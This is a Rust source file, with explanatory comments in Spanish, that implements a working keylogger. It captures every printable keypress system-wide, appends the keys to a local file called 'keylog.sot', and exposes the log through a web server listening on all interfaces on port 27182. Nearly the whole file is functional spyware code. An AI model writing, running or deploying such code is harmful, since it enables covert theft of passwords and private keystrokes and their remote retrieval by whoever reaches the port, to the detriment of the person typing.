use rdev::{listen, Event, EventType}; // Listen escucha el hardware, Event contiene los datos de lo que sucede
use std::io::Write; // Permite usar las funciones para escribir en archivos
use std::fs::{self, File, OpenOptions}; // File gestiona archivos y OpenOptions las opciones a la hora de abrirlos
use axum::{http::{header, StatusCode}, routing::get, Router}; // Status code le dice al navegador que todo ha ido bien y header indica al navegador como interpretar el servidor, Router se encarga de dirigir correctamente las peticiones y get solo acepta peticiones de tipo GET
use std::net::SocketAddr; // Permite usar sockets
use std::sync::{LazyLock, Mutex}; // LazyLock retrasa la creación de una variable hasta que se use una vez, Mutex permite crear variables seguras

const FILE_NAME: &str = "keylog.sot"; // Nombre del archivo que almacena caracteres y retransmite
static FILE: LazyLock<Mutex<File>> = LazyLock::new(|| { // Creo una función lambda para retrasar la inicialización del archivo/variable
    let file_options = OpenOptions::new().create(true).append(true).open(FILE_NAME).expect("Error al crear o abrir el archivo");
    /*create crea el archivo
      append dice si se borra todo el archivo en cada escritura, o se escribe al final
      open requiere una dirección para abrir o crear el archivo
      expect muestra un texto en caso de error*/
    let metadata = file_options.metadata().expect("El archivo no existe").len(); // Guardo el tamaño del archivo en bytes
    if metadata >= 5242880 { // Compruebo si es mayor o igual a 5 MB
        drop(file_options); // Borro la variable para evitar problemas
        fs::remove_file(FILE_NAME).expect("Ha fallado la eliminación"); // Borro el archivo
        let file_options = OpenOptions::new().create(true).append(true).open(FILE_NAME).expect("Fallo"); // Creo el archivo de nuevo
        Mutex::new(file_options)
    }
    else {
        Mutex::new(file_options) // Envuelve el resultado en Mutex para que el escribir de manera segura
    }
});

#[tokio::main] // Atributo que hace que tu función main sea asíncrona, configurando el motor tokio de fondo
async fn main() { // Al ser asíncrona permite ejecutar cualquier tipo de operación incluyendo los await, estos detienen la ejecución del código hasta terminar dicha operación
    std::thread::spawn(|| { // Creamos un nuevo hilo para evitar que la captura se detenga
        // if let es un if que hace que si el valor coincide con el requerido extrae su contenido y ejecuta el bloque
        if let Err(_) = listen(event_handler) { // usando listen, ejecuta la función event_handler en bucle infinito escuchando el teclado, al detectar algo llama la función
            eprintln!("Error") // en caso de fallo
        }
    });

    let web: Router = Router::new().route("/", get(serve_file)); // Define que cada vez que se acceda a la raiz web del puerto ejecutara serve_file

    let socket = SocketAddr::from(([0, 0, 0, 0], 27182)); // Creamos el socket con la IP y Puertos que escucharan

    let listener = tokio::net::TcpListener::bind(socket).await.unwrap(); // Le pide al sistema reservar y abrir el puerto, unwrap hace que si el puerto esta ocupado el programa fallara

    axum::serve(listener, web).await.unwrap(); // Inicia la web, enc caso de fallo corta el programa
}

fn event_handler(event: Event) { // Función que se llamara cada vez que el usuario realice una entrada
    if let EventType::KeyPress(_key) = event.event_type { // Filtra las pulsaciones de teclas del resto (Soltar tecla o mover el ratón)
        if let Some(key) = event.name { // intenta extraer el carácter imprimible de la tecla a través de event.name, en caso de no ser imprimible no se ejecuta
            print!("{key}"); // Muestra el caracter por pantalla
            if let Ok(mut file_write) = FILE.lock() { // Solicita permiso para acceder al archivo y lo bloquea durante su acceso
                if let Err(_) = write!(file_write, "{}", key) { // El "{}" sirve para meter el texto de 'key' de forma segura sin que rompa el formato.
                    eprintln!("No se pudo escribir") // Si la escritura falla muestra en la terminal
                }
            }
        }
    }
}

async fn serve_file() -> impl axum::response::IntoResponse { // Devuelve la web
    // Usando el sistema de archivos de tokio lee todo el archivo y lo convierte a string, el unwrap or else atrapa el error en una función lambda mostrando un texto de error
    let contenido = tokio::fs::read_to_string(FILE_NAME).await.unwrap_or_else(|_| "El archivo está vacío o aún no se ha creado localmente.".to_string());
    
    (StatusCode::OK, [(header::CONTENT_TYPE, "text/plain; charset=utf-8")], contenido,)
}